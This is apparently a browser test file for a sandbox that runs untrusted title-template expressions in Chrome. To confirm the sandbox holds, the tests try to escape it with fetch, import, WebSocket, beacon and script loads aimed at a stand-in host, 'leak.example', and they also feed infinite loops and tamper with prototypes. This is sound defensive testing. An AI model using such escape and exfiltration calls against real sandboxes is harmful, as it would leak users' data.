// The sandbox of `gitsheets/title` in a real browser: the installed Google
// Chrome, driven by playwright-core (which downloads no browser of its own).
// Needs `npm run build`. Without Chrome the tests are skipped on a developer's
// machine and fail in CI. specs/behaviors/titles.md "In a browser".

import { readFile } from 'node:fs/promises';

import { chromium, type Browser, type BrowserContext, type Page } from 'playwright-core';
import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, it } from 'vitest';

import { BAD_TEMPLATES, PARITY } from '../test-helpers/title-parity.js';
import { FRAME_SCRIPT_HASH, SANDBOX_FRAME_HTML } from './frame.js';
import type * as entry from './index.js';
import { createTitler } from './node.js';
import type { SandboxOptions, SandboxedTitler, TitleConfig } from './types.js';

const SITE = 'http://app.example';
const CONFIG: TitleConfig = { path: '${{ slug }}', title: '${{ last }}, ${{ first.trim() }}', format: { body: 'body' } };

// Kept by the page for the functions the tests run in it.
declare const gitsheets: typeof entry;
declare let titler: SandboxedTitler;
declare const document: { querySelectorAll(selector: string): ArrayLike<{ getAttribute(name: string): string | null }> };

const launched: Browser | Error = await chromium.launch({ channel: 'chrome' }).catch((error: Error) => error);

describe.skipIf(launched instanceof Error && !process.env['CI'])('the sandboxed titler in Chrome', () => {
  let browser: Browser;
  let context: BrowserContext;
  let page: Page;
  /** Every request but the page's own files. */
  let requests: string[];

  beforeAll(() => {
    if (launched instanceof Error) throw launched;
    browser = launched;
  });
  afterAll(() => browser?.close());

  async function open(policy?: string): Promise<void> {
    await page.goto(`${SITE}/?policy=${encodeURIComponent(policy ?? '')}`);
    await page.waitForFunction(() => 'gitsheets' in globalThis);
  }

  beforeEach(async () => {
    requests = [];
    // A zone and a locale the engine must not show.
    context = await browser.newContext({ timezoneId: 'America/New_York', locale: 'tr-TR' });
    await context.route('**/*', async (route) => {
      const url = new URL(route.request().url());
      if (url.origin === SITE && url.pathname === '/') {
        const policy = url.searchParams.get('policy');
        await route.fulfill({
          contentType: 'text/html',
          headers: policy ? { 'content-security-policy': policy } : {},
          body: '<!doctype html><title>page</title><body><script type="module" src="/main.js"></script>',
        });
      } else if (url.origin === SITE && url.pathname === '/main.js') {
        await route.fulfill({ contentType: 'text/javascript', body: "import * as all from '/title/index.js'; globalThis.gitsheets = all;" });
      } else if (url.origin === SITE && url.pathname === '/sandbox.html') {
        await route.fulfill({ contentType: 'text/html', body: SANDBOX_FRAME_HTML });
      } else if (url.origin === SITE && /^\/(title\/\w+|errors)\.js$/.test(url.pathname)) {
        await route.fulfill({ contentType: 'text/javascript', body: await readFile(new URL(`../../dist${url.pathname}`, import.meta.url)) });
      } else {
        requests.push(url.href);
        await route.abort();
      }
    });
    page = await context.newPage();
  });
  afterEach(() => context?.close());

  const create = (config: TitleConfig, options: SandboxOptions = {}): Promise<readonly string[]> =>
    page.evaluate(
      async ([config, options]) => {
        (globalThis as { titler?: SandboxedTitler }).titler = await gitsheets.createSandboxedTitler(config, options);
        return titler.fields;
      },
      [config, options] as const,
    );
  const titleOf = (record: Record<string, unknown>, key?: string) =>
    page.evaluate(([record, key]) => titler.titleOf(record, key), [record, key] as const);
  const expression = (text: string): TitleConfig => ({ path: '${{ slug }}', title: `\${{ ${text} }}` });

  it('titles the whole parity table as the core does', { timeout: 240_000 }, async () => {
    await open();
    // A function cannot be passed to the page; title.test.ts has that case.
    const cases = PARITY.filter(({ record }) => !Object.values(record).some((v) => typeof v === 'function'));
    const expected = await Promise.all(
      cases.map(async ({ config, record, key }) => {
        try {
          return (await createTitler(config)).titleOf(record, key);
        } catch (error) {
          return { code: (error as { code: string }).code };
        }
      }),
    );
    const actual: unknown[] = [];
    for (let i = 0; i < cases.length; i += 20) {
      actual.push(
        ...(await page.evaluate(
          (some) =>
            Promise.all(
              some.map(async ({ config, record, key }) => {
                // Long enough that only a hang, and no busy machine, is late.
                const titler = await gitsheets.createSandboxedTitler(config, { timeoutMs: 20_000, startTimeoutMs: 60_000 });
                try {
                  return await titler.titleOf(record, key);
                } catch (error) {
                  return { code: (error as { code: string }).code };
                } finally {
                  titler.dispose();
                }
              }),
            ),
          cases.slice(i, i + 20),
        )),
      );
    }
    cases.forEach(({ config, record, key }, i) => {
      expect.soft(actual[i], `${config.path} | ${config.title} | ${String(record['d'] ?? record['body'])} | ${key}`).toEqual(expected[i]);
    });
    expect(cases.length).toBeGreaterThan(800);
    expect(requests).toEqual([]);
  });

  it('refuses every template the core refuses, and leaves no frame behind', async () => {
    await open();
    for (const template of BAD_TEMPLATES) {
      for (const config of [{ path: '${{ slug }}', title: template }, { path: template }]) {
        const core = await createTitler(config).catch((error: { name: string; code: string }) => [error.name, error.code]);
        const sandboxed = await page.evaluate(
          (config) => gitsheets.createSandboxedTitler(config).then(() => 'made', (error: { name: string; code: string }) => [error.name, error.code]),
          config,
        );
        expect(sandboxed, template).toEqual(core);
      }
    }
    expect(await page.evaluate(() => document.querySelectorAll('iframe').length)).toBe(0);
  });

  it('runs in a frame of its own origin, and makes none for a template without expressions', async () => {
    await open();
    await create({ ...CONFIG, title: '${{ last }}' });
    expect(await titleOf({ slug: 'i', last: 'Hollowbrook' })).toEqual({ title: 'Hollowbrook', source: 'template' });
    expect(await page.evaluate(() => document.querySelectorAll('iframe').length)).toBe(0);

    expect(await create(CONFIG)).toEqual(['last', 'first']);
    expect(await page.evaluate(() => document.querySelectorAll('iframe')[0]!.getAttribute('sandbox'))).toBe('allow-scripts');
    const frame = page.frames()[1]!;
    expect(await frame.evaluate('origin')).toBe('null');
    expect(await frame.evaluate('(() => { try { return parent.document.title } catch (e) { return e.name } })()')).toBe('SecurityError');
  });

  it('titles many records in one call, each by its own content', async () => {
    await open();
    await create(CONFIG);
    const titles = await page.evaluate(
      () =>
        titler.titlesOf([
          { key: 'a', record: { last: 'Hollowbrook', first: ' Ines ' } },
          { key: 'b', record: { last: 'Only' } },
          { key: 'c', record: { body: '# A day' } },
          { key: 'd', record: { last: 'L', first: 'F', bad: () => 1 } },
          ...Array.from({ length: 2000 }, (_, i) => ({ key: `n${i}`, record: { last: 'N', first: String(i) } })),
        ]),
    );
    expect(titles.slice(0, 4)).toEqual([
      { title: 'Hollowbrook, Ines', source: 'template' },
      { title: 'b', source: 'key' },
      { title: 'A day', source: 'heading' },
      { title: 'd', source: 'key', reason: 'invalid_record' },
    ]);
    expect(titles.slice(4).every(({ title }, i) => title === `N, ${i}`)).toBe(true);
  });

  it('stops an expression that does not end, and goes on with the next record', async () => {
    await open();
    await create({ ...expression('(() => { while (spin); return name })()'), format: { body: 'body' } });
    const run = (spins: boolean[]) =>
      page.evaluate(
        (spins) => titler.titlesOf(spins.map((spin, i) => ({ key: `k${i}`, record: { spin, name: `N${i}`, ...(i === 1 ? { body: '# Heading' } : {}) } }))),
        spins,
      );
    const late = (i: number) => ({ title: `k${i}`, source: 'key', reason: 'timeout' });
    const ok = (i: number) => ({ title: `N${i}`, source: 'template' });
    const started = Date.now();
    expect(await run([false, true, false, true, false])).toEqual([
      ok(0),
      { title: 'Heading', source: 'heading', reason: 'timeout' },
      ok(2),
      late(3),
      ok(4),
    ]);
    // The page itself never stopped.
    expect(Date.now() - started).toBeLessThan(10_000);
    // Three in a row and the rest of the call is not tried; the next call is.
    expect(await run([true, false, true, true, true, false])).toEqual([late(0), ok(1), late(2), late(3), late(4), late(5)]);
    expect(await titleOf({ spin: false, name: 'After' }, 'k')).toEqual(ok(0) && { title: 'After', source: 'template' });
  });

  it('recovers from code that holds the worker after its answer', async () => {
    await open();
    await create(expression("(() => { if (spin) Promise.resolve().then(() => { for (;;); }); return 'done' })()"));
    const done = { title: 'done', source: 'template' };
    expect(await titleOf({ spin: true }, 'k')).toEqual(done);
    expect(await titleOf({ spin: false }, 'k')).toEqual(done);
  });

  it('gives an expression no way to the network, the page, or the worker’s own functions', async () => {
    await open();
    const reach = [
      "import('https://leak.example/module.js')",
      "import('data:text/javascript,0')",
      "new Function('return import(\"https://leak.example/function.js\")')()",
      "fetch('https://leak.example/fetch')",
      "importScripts('https://leak.example/import.js')",
      "new WebSocket('wss://leak.example/')",
      "new XMLHttpRequest()",
      "new EventSource('https://leak.example/events')",
      "new Worker('https://leak.example/worker.js')",
      'parent.document',
      'self.postMessage(1)',
      'location.href',
      'navigator.sendBeacon',
      'indexedDB.open("x")',
      'caches.open("x")',
    ];
    for (const text of reach) {
      await create(expression(`(() => { ${text}; return 'ran' })()`));
      // `import()` is syntax, so it runs, and its policy refuses the load.
      const ran = text.includes('import(') ? { title: 'ran', source: 'template' } : { title: 'k', source: 'key' };
      expect(await titleOf({}, 'k'), text).toEqual(ran);
    }
    await page.waitForTimeout(300);
    expect(requests).toEqual([]);

    // All that is left in scope are the language's own names.
    await create(
      expression(
        `(() => { const names = []; for (let o = globalThis; o !== Object.prototype && o; o = Object.getPrototypeOf(o)) names.push(...Reflect.ownKeys(o).map(String)); return names.join() })()`,
      ),
    );
    const { title } = await titleOf({}, 'k');
    expect(title.split(',').filter((name) => !/^(?:[A-Z]\w*|eval|is\w+|parse\w+|(?:en|de)code\w+|undefined|globalThis)$/.test(name))).toEqual([]);
    expect(title).not.toMatch(/Worker|Message|Event|Intl|WebAssembly|Atomics|SharedArrayBuffer/);
  });

  it('opens no door from the frame itself: its policy refuses every request', async () => {
    await open();
    await create(CONFIG);
    const frame = page.frames()[1]!;
    const refused = await frame.evaluate(`(async () => {
      const refusals = [];
      addEventListener('securitypolicyviolation', (e) => refusals.push(e.effectiveDirective));
      await fetch('https://leak.example/fetch').catch(() => {});
      const image = new Image(); image.src = 'https://leak.example/image.png';
      const script = document.createElement('script'); script.src = 'https://leak.example/script.js'; document.head.append(script);
      await new Promise((resolve) => setTimeout(resolve, 200));
      return refusals.sort();
    })()`);
    expect(refused).toEqual(['connect-src', 'img-src', 'script-src-elem']);
    expect(requests).toEqual([]);
  });

  it('takes only texts from the worker, cleaned and cut', async () => {
    await open();
    await create(expression("'a\\u001b[31m' + 'b\\n' + 'x'.repeat(20000)"));
    const { title } = await titleOf({}, 'k');
    expect(title.startsWith('a [31mb xxx')).toBe(true);
    expect(title.length).toBeLessThanOrEqual(10_000);
    // Code that replaces the built-ins the worker answers with changes titles, not their form.
    await create(expression("(() => { Object.defineProperty(Object.prototype, '0', { set() {}, configurable: true }); String.prototype.toString = () => ({}); return 'x' })()"));
    for (const answer of [await titleOf({}, 'k'), await titleOf({}, 'k')]) {
      expect(typeof answer.title).toBe('string');
      expect(['template', 'key']).toContain(answer.source);
    }
  });

  it('falls back once disposed, and for a call it was disposed under', async () => {
    await open();
    await create(expression('(() => { while (spin); return 1 })()'), { timeoutMs: 60_000 });
    const held = await page.evaluate(async () => {
      const title = titler.titleOf({ spin: true }, 'k');
      await new Promise((resolve) => setTimeout(resolve, 100));
      titler.dispose();
      return title;
    });
    expect(held).toEqual({ title: 'k', source: 'key', reason: 'disposed' });
    expect(await titleOf({ spin: false }, 'k')).toEqual(held);
    expect(await page.evaluate(() => document.querySelectorAll('iframe').length)).toBe(0);
  });

  describe('under a page’s own content security policy', () => {
    const STRICT = "default-src 'none'; script-src 'self'";
    const title = { title: 'Hollowbrook, Ines', source: 'template' };
    const record = { last: 'Hollowbrook', first: ' Ines' };

    it('a strict one blocks the frame made from a string, and creating the titler says so', async () => {
      await open(STRICT);
      await expect(create(CONFIG, { startTimeoutMs: 1000 })).rejects.toThrow(/did not start.*content security policy.*frameUrl/);
      expect(await page.evaluate(() => document.querySelectorAll('iframe').length)).toBe(0);
      // The plain titler needs nothing of it.
      expect(
        await page.evaluate(async (record) => (await gitsheets.createTitler({ path: 'x', title: '${{ last }}' })).titleOf(record), record),
      ).toEqual({ title: 'Hollowbrook', source: 'template' });
    });

    it('a strict one that frames its own pages allows a frame the page serves', async () => {
      await open(`${STRICT}; frame-src 'self'`);
      await create(CONFIG, { frameUrl: '/sandbox.html' });
      expect(await titleOf(record, 'k')).toEqual(title);
    });

    it('one that names the frame’s script, and allows evaluation and blob workers, allows the other', async () => {
      await open(`default-src 'none'; script-src 'self' '${FRAME_SCRIPT_HASH}' 'unsafe-eval'; worker-src blob:`);
      await create(CONFIG);
      expect(await titleOf(record, 'k')).toEqual(title);
    });
  });
});
